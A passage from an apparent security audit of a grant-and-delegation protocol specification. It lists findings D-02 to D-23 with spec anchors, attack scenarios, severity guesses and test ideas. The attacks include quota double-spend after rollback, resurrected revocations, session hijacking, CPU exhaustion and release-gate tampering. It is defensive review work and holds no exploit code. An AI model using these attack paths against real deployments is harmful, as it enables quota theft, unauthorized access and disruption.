- **Attack:** Grantee G holds `mail/send` 100 msgs `term` (or `seallink/coins`/`cost`) and uses all 100. An infrastructure attacker (VM-snapshot / backup operator) rolls the executor's local store back to a point where `used=10`, so witness_pos > store.pos → `JOURNAL_FENCED`. The only exit is attended recovery. After the 2 h wait, G sends 90 more invocations with fresh `iat`, which pass the `iat` cutoff and fresh nonces. Also lost from the rolled-back tail: `SEAL_SPENT` / `NAME_ROLE_CHANGED` / `GRANT_ROW_STOPPED` closures whose triggering tx was later evicted or reorged; `migration-applied` watermarks; `statement-head` / `manifest-head` watermarks; `assent` / `auth` nonces. The same amnesia can be forced without an attacker: disabling `bearer-sessions` or `service-migration`, or tightening replay schema validation, makes replay fail `JOURNAL_LOST`.
- **Property violated:** No quota double-spend, and no resurrection of revoked authority across crash or restore.
- **Why the spec permits it:** The recovery section lists exactly three permanent enforcements: `iat < boundary_header_time` → `INVOKE_REPLAY`; `use_tx_height <= boundary_height` → `SEAL_SPENT`; burn "EVERY pre-fencing unsettled reservation" (L216-218). Nothing reconstructs or floors settled usage, closures or watermarks that existed only in the lost tail.
- **Expected vs required:** Expected: recovery MUST either restore balances from verified receipts or treat every account touched since the last witnessed position as exhausted (`QUOTA_EXCEEDED`), and MUST re-arm closures. Required by the text: fresh invocations are admitted against the stale balances.
- **Severity guess:** HIGH. This is literally "replay after crash/restore to double-spend a budget", via the only normative recovery path.
- **Phase-2 test idea:** Journal with settlements exhausting a `term` quota → truncate the store (witness ahead) → `append(recovery)` + `boundary` → new invocation with `iat` > cutoff. Expect admit (bug). Also replay a journal containing `session-state` with `enabled_modules={"core"}` → `JOURNAL_LOST`.

### D-03 Overlay flush requires "local executor target" authentication, but the executor target is verified after the revocation refusals return (Steps 6–8 / 10c vs Step 9 / 10d)
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:203` (flush only after "backing grant & local executor target (executor or full executor_ref …)"; foreign-executor → "ZERO mutations"), `:126` ("returning the **first** failure"), `:155-157` (Step 7c role closures; Step 8 contract closures; concrete executor check only at Step 9), `:161-164` (10c closure "committed strictly when the grant targets this executor via … verified `executor_ref`"; 10d runs after 10c); `profiles/PROFILE-mail-v1.md:106-112` (trace-01: `executor_ref` grant, durable closure); `spec/SPEC-02-ledger-and-names.md:301` ("Reorgs or mempool eviction MUST NOT reopen a closed seal").
- **Attack:** (A) G holds an `executor_ref` `mail/read` grant (the trace-01 shape). Alice's low-fee revocation spend sits in the mempool. G's request hits 10c `revoked` → `SEAL_SPENT`, returned as the first failure before 10d verifies `executor_ref`, so the buffered closure is discarded. G (or anyone) floods the mempool, or waits for a reorg, to evict the revocation; G's grant is then live again. The same applies to concrete-executor grants refused at Step 7c (mempool `link.grant` rotation) or Step 8 (contract seal), since Step 9 has not yet verified `grant.executor`. (B) An implementation that flushes anyway lets a foreign-executor grant (one naming E_other, presented to E) cause durable writes at Steps 5.5, 7 and 8.
- **Property violated:** Durability of mempool-witnessed revocation, or zero-mutation on foreign-executor requests. Two conforming hosts disagree.
- **Why the spec permits it:** The flush precondition (L203) and the step order (L157/L164) conflict. The spec never says to evaluate executor-target binding out of order just to decide the flush.
- **Expected vs required:** Expected: evaluate the executor-target binding before any revocation step can return (or explicitly mandate a "peek"), so that closures persist for executor-bound grants only. Required by the text: the outcome is ambiguous.
- **Severity guess:** MEDIUM. Resurrection after eviction or reorg plus non-confluence; it affects the reference mail trace.
- **Phase-2 test idea:** Trace-01 variant: mempool spend observed via a request on the `executor_ref` grant → drop the spend from ChainView → re-invoke (expect `SEAL_SPENT` from Step 6d; check for admit). Foreign-executor grant with a spent contract seal → check journal length.

### D-04 Recovery cutoff trusts an operator-supplied `fenced_at` and any confirmed boundary block, which reopens replay of pre-crash invocations
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:215` (`fenced_at` only "monotonic `fenced_at >= prev_fenced_at`"; boundary block only "authenticate … against a confirmed active-chain `ChainView` block header"), `:216`, `:146(iv)`; `schemas/invocation.schema.json:13-45` (`Invocation.exp` unbounded `Uint53`), `:881`.
- **Attack:** After a rollback, recovery tooling (or a careless or malicious operator) writes `recovery{fenced_at=0 or the backup time, boundary=last block seen in the backup}`. Then `boundary_header_time > fenced_at+7200` clears the fence immediately, and the cutoff equals the backup time. A `mail/send` or `agent/tool` invocation executed after the backup but before the crash, with a long `exp`, is re-presented. Its nonce, `invocation_id` and receipt were lost, its `iat` is ≥ the cutoff, so it is executed a second time.
- **Property violated:** Exactly-once execution across restore.
- **Why the spec permits it:** No rule ties `fenced_at` or `boundary_height` to the decision clock (`clock_watermark`), the tip (e.g. within `LAG`), or the maximum `recorded_at` of the restored journal. `exp − iat` is unbounded.
- **Expected vs required:** Expected: reject a recovery whose `boundary_header_time` is older than the clock watermark minus S, or whose `fenced_at` is earlier than the last witnessed activity; bound invocation lifetime. Required by the text: accepted.
- **Severity guess:** MEDIUM. Double execution of external effects. Needs operator error, but nothing in the spec prevents it.
- **Phase-2 test idea:** `append(recovery, fenced_at=0, boundary=height 1)` on a ChainView with a recent tip → check `recovery_boundary_cleared` immediately. Then replay an invocation with `iat` > height-1 time that is absent from the journal → expect admit.

### D-05 Session extender's AuthEntry is never tracked: a revoked device keeps the bearer token it rotated in
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:186` (`opener_auth_seal` recorded at open), `:187` ("MUST preserve BOTH `existing.opener_auth_seal` AND `existing.member_entry_seal` unchanged …", "optionally rotates `bearer_token`"), `:189` (per-use checks only `opener_auth_seal` / `member_entry_seal`); `schemas/invocation.schema.json:764-792`.
- **Attack:** Name-mode recipient `id/bob` has devices A (honest) and B (later compromised). A opens a session. B sends `extend` with a new caller-chosen `bearer_token` T_B; the prior token is retired, so A is locked out. Bob notices and spends B's AuthEntry seal. Every per-use check consults only A's seal, so T_B keeps working until `exp`, up to 3600 s after the extend. B cannot extend again, but already holds a valid token.
- **Property violated:** Fast-to-halt on device revocation (the purpose of `opener_auth_seal`), and revocation racing.
- **Why the spec permits it:** The design deliberately refuses to overwrite the opener seal and records nothing about the extender.
- **Expected vs required:** Expected: append every extender's `entry.seal` (a set) and check all of them per use, or forbid token rotation by a non-opener key. Required by the text: admitted.
- **Severity guess:** MEDIUM. Bounded to 1 h, but it defeats a stated revocation guarantee and locks out the honest device.
- **Phase-2 test idea:** Open (A) → extend (B, new token) → mempool spend of B's AuthEntry seal → bearer use with T_B. Expect admit per spec. Contrast with spending A's seal (refused).

### D-06 `agent/session` operations are not bound to the grant or recipient that started the session (cross-grantee halt/checkpoint/start)
- **Anchors:** `profiles/PROFILE-agent-v1.md:18,49` (target authority by station slot; `station_slot_bindings[target]` is a `NamePin[]`), `:74-77` (`session_slot` free string with `prefix`/`hash_eq` predicates), `:104` (config hash), `:58`; `schemas/profile-agent.schema.json` `AgentSessionArgs`.
- **Attack:** Two recipients R1 and R2 hold `agent/session` grants for the same `station:<host>:<slot>`: either from one issuer under the same contract, or from two issuers both listed in `station_slot_bindings[target]`. R1 `start`s `session_slot="s"`. R2 sends `halt`, `checkpoint` or `start` with `session_slot="s"` and a valid config hash. The host has no rule tying slot "s" to R1's grant or `invocation_id`, so R2 halts (DoS) or checkpoints, restarts or overwrites R1's run.
- **Property violated:** Tenant isolation between grantees; authority confined to the session started under one's own grant.
- **Why the spec permits it:** Target authority is per station target and issuer only. Nothing defines session ownership, and whether the config hash is computed for the target session or for the host is unspecified.
- **Expected vs required:** Expected: the host MUST bind `session_slot` to the starting `(grant_id, recipient)` and refuse other grants (`GRANT_TARGET_UNAUTHORIZED`). Required by the text: admitted.
- **Severity guess:** MEDIUM. Cross-grant control of long-lived sessions.
- **Phase-2 test idea:** Two grants on the same target and contract with unconstrained `session_slot`: R1 `start` slot s, then R2 `halt` slot s. Check admission and receipts.

### D-07 `mail/list` `snapshot_id` is not bound to grant, target, folder or requester, so paging continues after revocation or across grants
- **Anchors:** `profiles/PROFILE-mail-v1.md:94-97`; `schemas/profile-mail.schema.json:20-33` (`MailListArgs`: `folder` + `snapshot_id`); `registry/actions.json:7-37` (`mail/list` `allows_executor_ref`/`allows_bearer_session` true, no quotas).
- **Attack:** Agent A holds broad grant G1 (any folder) and a narrow grant G2 (`folder eq "Invoices"`). A creates snapshot S of "Personal" via G1 `page=0`. The issuer revokes G1. Within 300 s A sends `mail/list page=1 folder="Invoices" snapshot_id=S` under G2. The where-predicate checks the *argument* `folder`, the snapshot is "provider-local" and unbound, and A receives later pages of the revoked "Personal" listing (message_id, sender_domain, size). The same works across mailboxes or grantees if a snapshot_id is learned.
- **Property violated:** Read scope (`where.folder`) and effective revocation of disclosure.
- **Why the spec permits it:** "Subsequent pages … MUST include `snapshot_id` … re-running the full §4 pipeline"; "If the grant's revocable seal is spent between page 0 and page 1, page 1 refuses `SEAL_SPENT`". This only covers the *same* grant. There is no binding rule.
- **Expected vs required:** Expected: a snapshot MUST be bound to `(grant_id, target, folder/filters, recipient)` and refused otherwise (`INVOKE_CONSTRAINT_FAILED`). Required by the text: undefined, likely admitted.
- **Severity guess:** MEDIUM. Metadata disclosure beyond scope or after revocation, inside a 300 s window.
- **Phase-2 test idea:** As above; also present S under a different target mailbox. Inspect the reference `mail/list` snapshot store keys.

### D-08 Federation never cryptographically proves that the presenter controls `grant.recipient`; `peer_ctx` is trusted
- **Anchors:** `spec/SPEC-07-services-and-portability.md:54` ("`peer_ctx` represents the pre-authenticated transport-adapter peer binding"), `:56`, `:70` (Phase-1 metering `used + 1 <= min(q.max, max_screening_cap)`), `:74` (key/group: "recipient signing policy MUST match `policy.trusted_peer_keys[peer_id]`"), `:75` (PII to `route_hops[0].actor == grant.recipient.name`); `spec/SPEC-06-grants-and-delegation.md:203` (flush after "caller credential, signature").
- **Attack:** A federation relay, hub or MITM-capable adapter (the "mail federation peer") holds a copy of a screening or disclosure grant issued by the vault holder, for example leaked or forwarded. It presents `peer_ctx{peer_id=P}` where `P == grant.recipient.name` (or P maps to the grant key). No signature by the recipient key, no auth challenge and no `recipient_auth_proof` is required, so screening is admitted. In Phase 2, once the holder approves, PII flows to whoever terminates the "direct hop". Phase-1 metering debits `+1` regardless of quota kind, so a `seallink/bytes` quota with `max` 2^64−1 is effectively unbounded when `max_screening_cap` is absent.
- **Property violated:** Recipient binding: a grant is not a bearer instrument, and PII goes only to the authorized recipient.
- **Why the spec permits it:** Peer authentication is delegated to an unspecified adapter. The key/group rule compares policies; it does not verify a signature.
- **Expected vs required:** Expected: require a fresh recipient-signed challenge (`seallink-auth-challenge/1` or a signed invocation, plus `recipient_auth_proof` for name mode) bound to channel or `peer_ctx`. Required by the text: admitted given `peer_ctx`.
- **Severity guess:** MEDIUM. PII exposure depends entirely on out-of-spec transport.
- **Phase-2 test idea:** Call the federation verifier with a valid grant and `peer_ctx` naming the recipient but no recipient signature. Check admit. Also use a bytes quota without `max_screening_cap` and loop.

### D-09 R8.5 exact DP has an exponential NO-instance search that is re-run on every invocation and bearer use (CPU DoS)
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:105-108` (`<= 8` ambiguous classes, "ZERO heuristic search-node cutoff!", "state-memoized DP"), `:157` (R8.5 "whenever a root grant carrying `delegate` is invoked — including direct depth-1"), `:69`, `:185(c)`, `:189` (`GRANT_CHILD_WIDER` propagates per bearer use); `schemas/grant.schema.json:216-280` (64 parent caps, 16 groups × 64 template caps); SPEC-05:36 (second R8.5 run against contract `machine_terms`).
- **Attack:** An attacker who is both issuer and recipient (any name owner with target authority at a shared host) builds a root with 8 parent caps. Seven "bins" have distinct capacities on two quota dimensions and a shared `where`; one huge cap is matched only by a decoy class, which keeps `pool_max <= max` satisfied. One group carries 8 template caps with distinct qmaps (so no collapse), each feasible in all 7 bins individually but jointly infeasible as bin-packing. With distinct residuals there is no symmetry collapse, so the DFS explores up to about 7^8 ≈ 5.8M states before `GRANT_CHILD_WIDER`. Each signed depth-1 invocation (cheap: fresh nonce) or each bearer use repeats the work, ×2 if contract-bound.
- **Property violated:** Bounded verifier CPU and memory. The "polynomial" claim holds only for bounded caps, with a large constant.
- **Why the spec permits it:** Exact search is mandatory and caching is not required. Hall's theorem forces NO-instances into ≤ 7 candidates, but that still allows 7^8 paths.
- **Expected vs required:** Expected: a normative node or step budget, a per-`grant_id` verdict cache, or a polynomial relaxation. Required by the text: a full search per request.
- **Severity guess:** MEDIUM. Authenticated but self-issuable amplification DoS.
- **Phase-2 test idea:** Generate such a grant and time the reference verifier on one depth-1 invocation; sweep bin and class counts to see scaling, and measure memory.

### D-10 Release-gate trust root is a mutable branch; attestation `repo_commit` is only format-checked and is per-implementer
- **Anchors:** `CONFORMANCE.md:64-65` ("exact 40-lowercase-hex `repo_commit`"), `:68` (trust root = "`refs/heads/main` … fetched via `+refs/heads/main:refs/seallink/trusted-main`"), `:70` (RC auto-selection "numeric RC selection `rc.10 > rc9`"), `:101-107`; `conformance/schemas/independent-verification.schema.json:71-100,143` (`repo_commit` per implementation, no cross-equality).
- **Attack:** (1) Anyone who lands one commit on `main` (compromised maintainer or CI token, malicious merge) rewrites `conformance/implementer-signers`, `ALLOWED_SIGNERS` and the gate scripts. Every later tag verification, including re-verification of old tags, runs against them. (2) With tag-push rights, re-point `v1.0.0-rcN` to a commit with byte-identical normative and vector files but trojaned `tools/**`, `.github/**` or `decisions/**`, and reuse the existing attestations: the digests match, `tag` matches, and `repo_commit` is not tied to the tag commit (go and rust may even attest different commits). Promotion to final then forbids *changes* to `tools/**` but carries the trojan forward. (3) An `sk-ssh-ed25519@…` alias of a release key passes the "neither appearing in `ALLOWED_SIGNERS`" check if that check compares SSH blobs; the alias ban is stated per file.
- **Property violated:** Integrity of the tree promoted to `v1.0.0`; separation of duties.
- **Why the spec permits it:** The only `repo_commit` requirement is a regex. The trust root is whatever `main` says at verification time. RC selection is by number, with no stated tag↔manifest binding.
- **Expected vs required:** Expected: `repo_commit` MUST equal `rev-parse <tag>^{commit}` (or its parent with a tree-equality proof) for both implementers; pin the signer set by signed commit or protected ref history; bind the selected RC name to the manifest `tag`; ban key aliases across files. Required by the text: format only.
- **Severity guess:** MEDIUM. Supply-chain path needing repo-write or tag-write capability.
- **Phase-2 test idea:** In a scratch repo, run the gate on a tag whose attestation `repo_commit` points elsewhere, and on attestations with go and rust `repo_commit`s that differ. Run the gate after mutating `main`'s signer file.

### D-11 Contradictory release-freeze rules: SPEC-00 allows non-normative errata between RC and final; CONFORMANCE forbids them
- **Anchors:** `spec/SPEC-00-architecture.md:121` ("strictly non-normative editorial errata outside the 41 normative files and `vectors/` may land only if all hashes and live regtest evidence remain byte-identical"), `:113` (disagreement ⇒ "release is defective"); `CONFORMANCE.md:70` ("Zero changes … `tools/**` … `decisions/**` … `.github/**`"; only `README.md`/`CHANGELOG.md`, the GUIDE-01 version line, and a fresh `independent-verification.json`).
- **Attack:** Between `rcN` and `v1.0.0`, land a change in `tools/`, `guides/`, `profiles/drafts/` or `.github/` that leaves every hash unchanged. Under SPEC-00 this is permitted. A gate or auditor following SPEC-00 accepts it, so non-requalified code ships in final. The unqualified "`README.md`" allowance (basename or path?) also admits edits to `profiles/README.md` and `profiles/drafts/README.md`.
- **Property violated:** Single source of truth for the freeze; no unqualified change between RC and final.
- **Why the spec permits it:** The two normative documents state different allowlists.
- **Expected vs required:** Expected: one rule (CONFORMANCE's whole-tree allowlist with exact paths). Required by the text: a contradiction.
- **Severity guess:** MEDIUM. A contradictory MUST in a release gate.
- **Phase-2 test idea:** `--promoted-from` dry-run with a `tools/` byte change and with a `profiles/README.md` change; record the verdict versus the SPEC-00 wording.

### D-12 `predecessor_grant_seals[]` is chosen by the source, never approved by the holder, and may be empty
- **Anchors:** `spec/SPEC-07-services-and-portability.md:37` (source "attesting authoritatively … the complete list"), `:38`, `:40(a)`, `:41(b)` (assent `target_id = id(seallink-migration/1)`); `schemas/manifest.schema.json:645-657` (`predecessor_grant_seals` `maxItems 256`, no `minItems`); `schemas/invocation.schema.json:1092-1113` (`MigrationManifest` carries no seal list).
- **Attack:** The source (buggy, or with partial replica state) signs a fence listing `[]`, or listing unrelated already-spent outpoints, and omits concrete grant X. The holder revokes only the attested seals (step 3). The dest checks only the listed seals and activates. Grant X stays live at any unfenced source replica, so grantee X consumes old-provider quota while the holder issues "reconciled remaining quotas" at the dest: double authority across providers.
- **Property violated:** Exclusive cut-over; "without creating duplicate authorized effects".
- **Why the spec permits it:** Neither the holder assent nor the migration payload binds the list. Completeness is unverifiable and an empty list passes vacuously.
- **Expected vs required:** Expected: the holder assent MUST cover the seal list (e.g. a `predecessor_seals_sha256` in the migration), or the holder signs the fence. Required by the text: activation admitted.
- **Severity guess:** MEDIUM-LOW. Needs a defective or malicious source plus an unfenced replica.
- **Phase-2 test idea:** Activate with an empty list while a live concrete grant naming the source exists. Expect admit.

### D-13 Migration proof (a): the `absent_from_utxo` branch skips the spend-depth requirement
- **Anchors:** `spec/SPEC-07-services-and-portability.md:40` ("… `spent_by_txid` … at depth `>= operator_min_depth` OR confirmed `absent_from_utxo == true` … when `(tip_height - p_cre_h) >= operator_min_depth`"); `spec/SPEC-02-ledger-and-names.md:301`; `CONFORMANCE.md:53`.
- **Attack:** An old predecessor seal (created ≥ min_depth ago) is spent 1 block before activation. Branch 1 fails on depth. Branch 2 passes, because the UTXO is absent and the *creation* depth satisfies the condition. The dest activates. A 1-block reorg un-spends the predecessor seal, and stale source replicas serve the grant again while the dest is active.
- **Property violated:** Reorg-safe predecessor closure before activation.
- **Why the spec permits it:** The depth condition is placed on `p_cre_h`, not on the spend height.
- **Expected vs required:** Expected: spend depth ≥ `operator_min_depth` on every branch (or `CHAIN_DEPTH_INSUFFICIENT`). Required by the text: admit.
- **Severity guess:** MEDIUM-LOW.
- **Phase-2 test idea:** ChainView with `absent_from_utxo=true`, spend 1 conf deep, old creation. Activation should be admitted per the text.

### D-14 Zero-debit `halt` cap: under-specified key, refund-based flooding, one-shot "kill-only" grants, and session quotas that block halts
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:69` (cap keyed `(account, grant_id, [row_ordinal], resource, window, bucket_id)`, "decrementing … `outcome == "refused"`", cap `max(1, starts_ceiling)` / `1`), `:194` (extra session quotas (iii) apply to every bearer use; cap enforced across extra session accounts); `profiles/PROFILE-agent-v1.md:107`; `registry/constraints.json:73-108` (`cost`/`tokens`/`bytes` reserve formulas fail closed); `schemas/invocation.schema.json:827` (`session-use.op` optional).
- **Attack:** (a) Halts on a bogus `session_slot` settle `refused`, which decrements the counter, so the halt loop is unbounded at 2 journal entries each (the stated anti-flooding goal is void). (b) A "kill-only" grant (`starts max "0"`) permits exactly one halt per bucket ever, so the second emergency halt gets `QUOTA_EXCEEDED`. (c) A bearer session declaring a non-target-scoped `seallink/cost` or `tokens` quota makes every `agent/session halt` via the bearer path fail `QUOTA_EXCEEDED` (no `max_cost` in `AgentSessionArgs`). A non-target-scoped `duration` session quota caps halts at 1 per bucket, shared by every session of the grant (the key uses `grant_id`). (d) The key omits `kind` and `unit`, so a count/starts line and a duration line on the same `(resource, window)` collide. Hosts that count lines and hosts that count entries diverge, and the mapping of `starts_ceiling` to a duration key is unspecified.
- **Property violated:** Halt is always available; journal flooding is bounded; hosts converge.
- **Why the spec permits it:** The quoted rules above.
- **Expected vs required:** Expected: count *entries* by `(account, grant_id, row, kind="seallink/count", unit="starts", …)`; do not decrement on refused; exempt halt from non-count/duration debits; floor the cap at ≥ 1 per running session. Required by the text: the behaviours above.
- **Severity guess:** MEDIUM-LOW.
- **Phase-2 test idea:** The four sub-cases as vectors; compare reference counts with an entries-based oracle.

### D-15 Recovery cutoff and burn semantics contradict each other
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:163` (10c uses `recovery_boundary_height`), `:215` (both `recovery` and `boundary` advance cutoffs via `max`), `:217` (`use_tx_height <= boundary_height`), `:146(iv)`/`:216` (`boundary_header_time`), `:218` (burn on BOTH `append(recovery)` AND `replay_persisted_entries`), `:219(b)` ("unsettled `reservation` entries as `uncertain`").
- **Attack:** After `recovery{boundary_height=H1}`, the operator appends `boundary{H2}` to clear the 2 h wait, or keeps appending boundaries later. A single-use grantee whose 0x11 spend confirmed in (H1, H2] (made during the fence wait) gets `SEAL_SPENT` (grant bricked) on L163 hosts and admit on L217 hosts. Each later `boundary` ratchets the `iat` and height cutoffs forward, refusing legitimate fresh traffic. On an ordinary restart, one host burns post-recovery unsettled reservations (`INVOKE_REPLAY`) while another returns `UNCERTAIN`.
- **Property violated:** Hosts converge; no spurious destruction of single-use authority.
- **Why the spec permits it:** Two different variables are used for the same cutoff, and the burn scope ("pre-fencing") is undefined.
- **Expected vs required:** Expected: freeze the cutoff at the recovery entry; define "pre-fencing" by journal position. Required by the text: ambiguous.
- **Severity guess:** MEDIUM-LOW (confluence and DoS).
- **Phase-2 test idea:** The vectors above under both interpretations; compare against the reference.

### D-16 Per-use `link.grant` re-resolution pinned to `root_recent_height` may miss post-issuance rotation (and the field is optional)
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:190` ("Re-resolve root issuer `link.grant` using exact `root_recent_height`"), `:155` (Step 7c continuity), `:191` (notary act re-verified afterwards); `schemas/invocation.schema.json:792` (`root_recent_height` optional).
- **Attack:** The issuer performs an emergency rotation of `link.grant` A→B after a session opens. No signed invocation has yet persisted a `NAME_ROLE_CHANGED` closure. A per-use check that *resolves* `link.grant` at `root_recent_height` sees A = `grant.role_policy` and continues, so bearer uses survive the rotation until `exp` or extension. A session-state persisted without `root_recent_height` makes the behaviour undefined.
- **Property violated:** Emergency role rotation terminates derived authority.
- **Why the spec permits it:** "using exact `root_recent_height`" admits a point-in-time reading; continuity to the tip is not restated for bearer use.
- **Expected vs required:** Expected: a continuity check from `root_recent_height` to the live tip, with `root_recent_height` required in `session-state`. Required by the text: ambiguous.
- **Severity guess:** MEDIUM-LOW.
- **Phase-2 test idea:** Open a session, then rotate `link.grant` in ChainView with no closure, then make a bearer use. Also test with `root_recent_height` omitted from the seed.

### D-17 Session prose vs schema: `close` must carry `quotas`; `session-state` mandatory fields are optional; Class-2 open for Class-1 actions
- **Anchors:** `schemas/invocation.schema.json:132` (`SessionOpen.payload.required` includes `quotas` for all ops), `:764-792` (`session-state`: `proof_path`, `quotas`, `root_recent_height` optional); `spec/SPEC-06-grants-and-delegation.md:185(d)` ("vacuously satisfied when `op == "close"` omits `quotas`"), `:186`/`:191` ("MANDATORY non-empty `proof_path`"), `:180` ("Risk Class 2, `5400s`"); `registry/actions.json` (`agent/tool`, `agent/session`, `mail/send` `risk_class: 1`).
- **Attack:** A client implementing the prose sends `close` without `quotas` and gets a schema refusal, so the token revocation ("kill switch") fails while uses continue until `exp`. A host writing schema-valid `session-state` without `quotas` or `proof_path` either loses session ceilings after replay or bricks the session (host-dependent). `open` and `close` run at 5400 s freshness even for Class-1 actions.
- **Property violated:** Close is reliably available; prose = schema = registry (SPEC-00:113).
- **Why the spec permits it:** Direct contradiction.
- **Expected vs required:** Expected: make `quotas` optional on `close`; require `proof_path`, `quotas` and `root_recent_height` on `open`/`extend` state. Required by the text: inconsistent.
- **Severity guess:** MEDIUM-LOW.
- **Phase-2 test idea:** A `close` without `quotas` against the reference wire validator; replay a `session-state` lacking `quotas`, then use the session.

### D-18 SPEC-05 checks the nonexistent `parent.delegate.notary_name`, so per-group notary designation is not enforced
- **Anchors:** `spec/SPEC-05-contracts-and-credentials.md:151` ("plus `notary.name == parent.delegate.notary_name` when configured"); `schemas/grant.schema.json:216-271` (`notary_name` lives at `delegate.groups[].template.notary_name`; `delegate` has no `notary_name`); `spec/SPEC-06-grants-and-delegation.md:119-120`.
- **Attack:** The root pins `notaries=[N1,N2]`. Group G1 (`required_act`) designates N1; G2 designates N2. The literal check finds `delegate.notary_name` "not configured" and accepts any pinned notary. N2 (trusted only for G2) signs `child-within-parent` for G1's rows, and the delegate signer, colluding with N2, issues G1 children that N1 refused.
- **Property violated:** Delegation approval stays within the designated notary; issuer intent.
- **Why the spec permits it:** A field-path mismatch between prose and schema.
- **Expected vs required:** Expected: `notary.name == group.template.notary_name` (`NOTARY_REQUIRED`). Required by the text: membership in `notaries[]` only.
- **Severity guess:** MEDIUM-LOW.
- **Phase-2 test idea:** The vector above; check the reference refusal.

### D-19 Settlement `bucket_id`/`grant_id` derivation is unspecified, enabling cross-bucket refunds
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:72-73`, `:76-80` (Pass-0 key omits `bucket_id`; "`settlement.recorded_at = receipt.payload.recorded_at`"); `schemas/invocation.schema.json:69-90` (receipt settlements lack `bucket_id`/`grant_id`), `:533-548` (`JournalSettlementLine` requires both).
- **Attack:** With a `seconds:60` quota, reserve at t=59 (bucket `sec:0`); the receipt is `recorded_at=61` with `released=reserved`. A host that derives the settlement bucket from `recorded_at` credits `sec:60`. The current bucket's `used` is then lowered (signed arithmetic gives extra capacity; unsigned arithmetic underflows into DoS) while `sec:0` stays charged. Repeating this every period lets a grantee exceed `max` per window.
- **Property violated:** Exact per-bucket conservation; hosts converge on replay.
- **Why the spec permits it:** Nothing says the settlement line inherits the reservation line's `bucket_id`/`grant_id`.
- **Expected vs required:** Expected: MUST copy them from the matched reservation line; replay MUST refuse a mismatch (`JOURNAL_LOST`). Required by the text: silent.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** A boundary-crossing settlement vector; inspect balances after live commit and after replay.

### D-20 Ambiguous CAS outcomes: "discard on failure" self-fences, and a crash after a refused write commits it on restart
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:212` (`advance(...)`), `:213` ("On any live transient CAS failure (fenced or unreadable witness), `staged_entry` MUST be discarded immediately"), `:214(4)` (Pending completion when `store.pos == witness.pos + 1`), `:214(6)`; `OPEN-QUESTIONS.md:14` (OQ-003 witness transport open).
- **Attack:** A network attacker between the executor and the witness drops CAS *responses*. The witness has advanced, the executor discards → `witness_pos > store.pos` → permanent `JOURNAL_FENCED` → attended recovery (and D-02 amnesia). Conversely, if the WAL tail was durable before a CAS timeout and the process dies before the local truncate, restart Pending completion commits a reservation whose caller saw a refusal. The invocation is then stuck `UNCERTAIN` forever, and for `single_use` the grant is consumed without effect.
- **Property violated:** Liveness; refused requests leave no state.
- **Why the spec permits it:** There is no idempotent-retry or read-back rule for an indeterminate CAS, and "discard" is not required to be durable before reporting.
- **Expected vs required:** Expected: on indeterminate CAS, read back the witness and adopt `(pos+1, c)` if it matches the staged entry; durably truncate before responding. Required by the text: discard.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Fault-injecting witness stub (apply then error); crash between WAL write and CAS with a refused response.

### D-21 Unsigned caller-supplied `bearer_token` allows front-running token substitution and gives a token-in-use oracle
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:181` (token format checked at step 2, before signature step 4), `:186` ("adopts an optional caller-supplied … `bearer_token`"; collision → `SESSION_INVALID`), `:187` (extend rotation); `schemas/invocation.schema.json:124-170` (`SessionOpen.payload` has no token field).
- **Attack:** Any party that sees a signed `open`/`extend` before it is submitted (harness proxy, logs, relay) submits it first with its own `bearer_token`. It obtains the session; the legitimate submission gets `INVOKE_REPLAY`, and for `extend` the victim's token is retired. Separately, an authenticated grantee can test whether any 64-hex value is a live, closed or superseded token of another tenant, since collision is reported as `SESSION_INVALID`. This matters where harnesses use deterministic tokens.
- **Property violated:** Session binding to the signer's intent; no cross-tenant oracle.
- **Why the spec permits it:** The token is not covered by the signature.
- **Expected vs required:** Expected: sign `token_sha256` in the payload (or forbid caller tokens in production); refuse collisions without distinguishing them. Required by the text: accepted.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Submit a captured `open` with attacker token T, then the legitimate one; probe a known token from a second grant.

### D-22 Bearer session scoping: opener-declared count ceilings can be silently ignored, and sessions cannot be narrowed by action
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:185(d)`, `:194` (extra session quota applicability (i)–(iii)), `:189`; `registry/actions.json:7-70` (`mail/list`, `mail/read`: bearer allowed, no required quotas); `profiles/PROFILE-agent-v1.md:110` ("restricted strictly to compute/tool quotas").
- **Attack:** The opener sets `session.quotas=[{seallink/count,"global","calls",term,10}]` to cap an untrusted model SDK. The 3-tuple is on no capability, so rules (i)–(iii) all fail and the quota never debits: the SDK makes unlimited `agent/tool` calls (up to grant caps). The same token also reaches every quota-free action the backing grant contains (e.g. `mail/read` via `executor_ref`), because `SessionOpen` has no action allowlist.
- **Property violated:** The session ceiling is a real bound (the PROFILE-agent claim).
- **Why the spec permits it:** The applicability rules drop such entries, open-time check (d) does not reject them, and there is no action field.
- **Expected vs required:** Expected: reject non-applicable session quotas at `open` (`SESSION_INVALID`) and add `actions[]` to `SessionOpen`. Required by the text: accepted and ignored.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Open with such a quota and make 11 tool uses; then a `mail/read` use through the agent session.

### D-23 The migration watermark has no source `journal_id`, causing lockouts after a source reset and resets at the destination
- **Anchors:** `spec/SPEC-07-services-and-portability.md:43(d)` (key `(holder_name, holder_registration, service_type, label, source_name, source_registration)`); `schemas/invocation.schema.json:847-866` (`migration-applied` has no source `journal_id`/commitment); `spec/SPEC-06-grants-and-delegation.md:211`.
- **Attack:** The source recovers to a fresh journal at a lower `pos`, so every later cooperative migration of that `(holder, label)` to this destination is refused `SERVICE_MIGRATION_INVALID` (permanent DoS). Conversely, a destination start-anew (D-02) drops the watermark, so an older signed migration (assent still within its 72 h TTL) can be re-activated. Positions from two different source journals are compared as if ordered.
- **Property violated:** Monotonicity tied to a specific journal lineage.
- **Why the spec permits it:** The key omits journal identity.
- **Expected vs required:** Expected: key by `source_journal_id` (in the fence) plus pos, or by commitment-chain proof. Required by the text: pos only.
- **Severity guess:** LOW-MEDIUM.
